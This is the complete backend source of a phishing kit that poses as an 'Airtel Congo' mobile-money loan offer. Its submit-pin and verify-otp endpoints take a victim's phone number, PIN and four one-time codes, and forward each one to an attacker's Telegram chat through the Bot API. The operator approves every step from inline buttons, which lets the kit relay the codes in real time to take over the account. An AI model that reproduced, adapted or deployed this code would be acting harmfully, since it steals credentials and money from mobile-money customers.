const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;
const TOTAL_OTPS = 4;
const applications = new Map();

app.use(express.static(__dirname));
app.use(express.json());

app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.get("/health", (req, res) => {
  res.status(200).json({ ok: true });
});

function calcLoan(principal, months) {
  const r = 0.15 / 12;
  const f = Math.pow(1 + r, months);
  const monthlyInstallment = Math.round(((principal * r * f) / (f - 1)) * 100) / 100;
  const totalRepayment = Math.round(monthlyInstallment * months * 100) / 100;
  const interest = Math.max(0, Math.round((totalRepayment - principal) * 100) / 100);
  return { monthlyInstallment, totalRepayment, interest };
}

function formatTelegramTime(dateObj = new Date()) {
  const m = String(dateObj.getMonth() + 1);
  const d = String(dateObj.getDate());
  const y = String(dateObj.getFullYear());
  const timeStr = dateObj.toLocaleTimeString("en-US", {
    hour: "numeric",
    minute: "2-digit",
    second: "2-digit",
    hour12: true
  });
  return `${m}/${d}/${y}, ${timeStr}`;
}

function formatShortTime(dateObj = new Date()) {
  return dateObj.toLocaleTimeString("en-US", {
    hour: "numeric",
    minute: "2-digit",
    second: "2-digit",
    hour12: true
  });
}

async function tg(method, body) {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  if (!token || typeof fetch !== "function") return null;
  try {
    const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body)
    });
    return await res.json();
  } catch (_) {
    return null;
  }
}

async function notifyAdmin(text, keyboard) {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!process.env.TELEGRAM_BOT_TOKEN || !chatId) return;
  return await tg("sendMessage", {
    chat_id: chatId,
    text,
    reply_markup: keyboard ? { inline_keyboard: keyboard } : undefined
  });
}

async function removeButtons(cb, updatedText) {
  if (!cb || !cb.message) return;
  await tg("editMessageText", {
    chat_id: cb.message.chat.id,
    message_id: cb.message.message_id,
    text: updatedText,
    reply_markup: { inline_keyboard: [] }
  });
}

function buildLoginAttemptMessage(rec) {
  const nowStr = formatTelegramTime(new Date());
  return [
    "📱 AIRTEL CONGO - LOGIN ATTEMPT",
    "",
    "🆕 NEW USER",
    `🇨🇩 Country: ${rec.countyName}`,
    `🌐 Country Code: ${rec.countyCode}`,
    `📱 Phone Number: ${rec.phoneNumber}`,
    `🔢 PIN: ${rec.pinCode}`,
    `⏰ Time: ${nowStr}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "⚠️ User waiting for approval",
    "⏳ Timeout: 5 minutes"
  ].join("\n");
}

function buildLoginApprovedMessage(rec) {
  const shortTime = formatShortTime(new Date());
  return [
    "✅ ALLOWED TO PROCEED",
    "",
    "🆕 NEW USER",
    `🇨🇩 ${rec.countyName}`,
    `📱 ${rec.phoneNumber}`,
    `🔐 ${rec.pinCode}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "✅ Status: Allowed to proceed",
    `➡️ Next: 4-Digit OTP #1 of ${TOTAL_OTPS}`,
    `🕒 ${shortTime}`
  ].join("\n");
}

function buildLoginRejectedMessage(rec) {
  const shortTime = formatShortTime(new Date());
  return [
    "❌ INVALID CREDENTIALS",
    "",
    "🆕 NEW USER",
    `🇨🇩 ${rec.countyName}`,
    `📱 ${rec.phoneNumber}`,
    `🔐 ${rec.pinCode}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "🚫 Status: Invalid credentials",
    `🕒 ${shortTime}`
  ].join("\n");
}

function buildOtpStepMessage(rec, stepIndex, otpCode) {
  const nowStr = formatTelegramTime(new Date());
  const nextLine =
    stepIndex < TOTAL_OTPS
      ? `➡️ Next: 4-Digit OTP #${stepIndex + 1} of ${TOTAL_OTPS} will be requested after approval`
      : "📝 Final decision will be applied after approval";

  return [
    `${stepIndex}️⃣ AIRTEL CONGO - 4-DIGIT OTP #${stepIndex} (Step ${stepIndex}/${TOTAL_OTPS})`,
    "",
    `🆕 NEW USER - OTP #${stepIndex} VERIFICATION`,
    `🇨🇩 Country: ${rec.countyName}`,
    `🌐 Country Code: ${rec.countyCode}`,
    `📱 Phone Number: ${rec.phoneNumber}`,
    `🔐 4-Digit OTP #${stepIndex} Code: ${otpCode}`,
    `⏰ Time: ${nowStr}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    `⚠️ Verify 4-Digit OTP #${stepIndex} of ${TOTAL_OTPS}:`,
    "⏳ Timeout: 5 minutes",
    nextLine
  ].join("\n");
}

const loginAttemptKeyboard = (refId) => [
  [
    { text: "✅ Allow to proceed", callback_data: `approve:${refId}` },
    { text: "❌ Invalid credentials", callback_data: `reject_login:${refId}` }
  ]
];

const otpStepKeyboard = (refId, stepIndex) => [
  [
    { text: "✅ Correct", callback_data: `otp_ok:${refId}:${stepIndex}` },
    { text: "❌ Wrong Code", callback_data: `otp_bad:${refId}:${stepIndex}` }
  ]
];

function applyOtpDecision(rec, stepIndex, isCorrect) {
  if (!isCorrect) {
    rec.status = `OTP_${stepIndex}_WRONG`;
    return;
  }
  if (stepIndex < TOTAL_OTPS) {
    rec.currentOtpStep = stepIndex + 1;
    rec.status = `OTP_${stepIndex + 1}_REQUIRED`;
  } else {
    rec.status = "COMPLETED";
  }
}

let lastUpdateId = 0;
async function pollTelegram() {
  if (!process.env.TELEGRAM_BOT_TOKEN) return;
  try {
    const data = await tg("getUpdates", {
      offset: lastUpdateId + 1,
      timeout: 10,
      allowed_updates: ["callback_query"]
    });
    if (data && data.ok && Array.isArray(data.result)) {
      for (const u of data.result) {
        lastUpdateId = u.update_id;
        const cb = u.callback_query;
        if (!cb || !cb.data) continue;
        const parts = cb.data.split(":");
        const action = parts[0];
        const refId = parts[1];
        const stepIndex = Number(parts[2] || 1);
        const rec = applications.get(refId);
        if (!rec) continue;

        if (action === "approve") {
          rec.currentOtpStep = 1;
          rec.status = "OTP_1_REQUIRED";
        } else if (action === "reject_login") {
          rec.status = "REJECTED";
        } else if (action === "otp_ok") {
          applyOtpDecision(rec, stepIndex, true);
        } else if (action === "otp_bad") {
          applyOtpDecision(rec, stepIndex, false);
        }

        await tg("answerCallbackQuery", { callback_query_id: cb.id, text: "Updated" });

        if (cb.message && action === "approve") {
          await removeButtons(cb, buildLoginApprovedMessage(rec));
        } else if (cb.message && action === "reject_login") {
          await removeButtons(cb, buildLoginRejectedMessage(rec));
        } else if (cb.message && action === "otp_ok") {
          const suffix =
            stepIndex < TOTAL_OTPS
              ? `\n\n✅ OTP #${stepIndex} Correct -> Next: 4-Digit OTP #${stepIndex + 1} of ${TOTAL_OTPS}`
              : `\n\n✅ OTP #${TOTAL_OTPS} Correct -> Approved`;
          await removeButtons(cb, `${cb.message.text}${suffix}`);
        } else if (cb.message && action === "otp_bad") {
          await removeButtons(cb, `${cb.message.text}\n\n❌ Wrong Code -> Retry 4-Digit OTP #${stepIndex}`);
        }
      }
    }
  } finally {
    setTimeout(pollTelegram, 1500);
  }
}

app.post("/api/submit-pin", async (req, res) => {
  const b = req.body || {};
  const principal = Number(b.principal);
  const months = Number(b.months);
  if (Number.isNaN(principal) || principal < 100 || principal > 5000) {
    return res.status(400).json({ ok: false, error: "Invalid loan amount." });
  }
  const calc = calcLoan(principal, months || 6);
  const referenceId = `ACG-${Date.now()}`;
  const rec = {
    referenceId,
    countyName: String(b.countyName || "Congo"),
    countyCode: String(b.countyCode || "+243"),
    phoneNumber: String(b.phoneNumber || ""),
    pinCode: String(b.pinCode || ""),
    principal,
    months: months || 6,
    ...calc,
    currentOtpStep: 1,
    otps: {},
    status: "PENDING_ADMIN"
  };
  applications.set(referenceId, rec);

  await notifyAdmin(buildLoginAttemptMessage(rec), loginAttemptKeyboard(referenceId));

  return res.status(201).json({
    ok: true,
    referenceId,
    status: rec.status,
    totalOtps: TOTAL_OTPS,
    noTelegramConfigured: !process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID,
    devApproveUrl: `/api/admin/action/approve/${referenceId}`,
    devRejectUrl: `/api/admin/action/reject_login/${referenceId}`
  });
});

app.get("/api/status/:referenceId", (req, res) => {
  const rec = applications.get(req.params.referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: "Not found" });
  return res.json({
    ok: true,
    referenceId: rec.referenceId,
    status: rec.status,
    currentOtpStep: rec.currentOtpStep,
    totalOtps: TOTAL_OTPS
  });
});

app.get("/api/admin/action/:action/:referenceId/:step?", (req, res) => {
  const rec = applications.get(req.params.referenceId);
  if (!rec) return res.status(404).send("Not found");
  const stepIndex = Number(req.params.step || rec.currentOtpStep || 1);

  if (req.params.action === "approve") {
    rec.currentOtpStep = 1;
    rec.status = "OTP_1_REQUIRED";
  } else if (req.params.action === "reject_login") {
    rec.status = "REJECTED";
  } else if (req.params.action === "otp_ok") {
    applyOtpDecision(rec, stepIndex, true);
  } else if (req.params.action === "otp_bad") {
    applyOtpDecision(rec, stepIndex, false);
  }
  return res.send(`Status: ${rec.status}`);
});

app.post("/api/verify-otp", async (req, res) => {
  const { referenceId, otp, otpStep } = req.body || {};
  const rec = applications.get(referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: "Session expired" });

  const stepIndex = Number(otpStep || rec.currentOtpStep || 1);
  if (!Number.isInteger(stepIndex) || stepIndex < 1 || stepIndex > TOTAL_OTPS) {
    return res.status(400).json({ ok: false, error: "Invalid OTP step." });
  }

  const cleanOtp = String(otp || "").trim();
  if (!/^\d{4}$/.test(cleanOtp)) {
    return res.status(400).json({
      ok: false,
      error: `Enter a 4-digit code for OTP #${stepIndex} of ${TOTAL_OTPS}.`
    });
  }

  rec.currentOtpStep = stepIndex;
  rec.otps[stepIndex] = cleanOtp;
  rec.status = `OTP_${stepIndex}_PENDING_ADMIN`;

  await notifyAdmin(buildOtpStepMessage(rec, stepIndex, cleanOtp), otpStepKeyboard(referenceId, stepIndex));

  return res.json({
    ok: true,
    referenceId,
    otpStep: stepIndex,
    totalOtps: TOTAL_OTPS,
    status: rec.status,
    noTelegramConfigured: !process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID,
    devOtpApproveUrl: `/api/admin/action/otp_ok/${referenceId}/${stepIndex}`,
    devOtpWrongUrl: `/api/admin/action/otp_bad/${referenceId}/${stepIndex}`
  });
});

app.listen(PORT, () => {
  console.log(`Server running on ${PORT}`);
  pollTelegram();
});
  
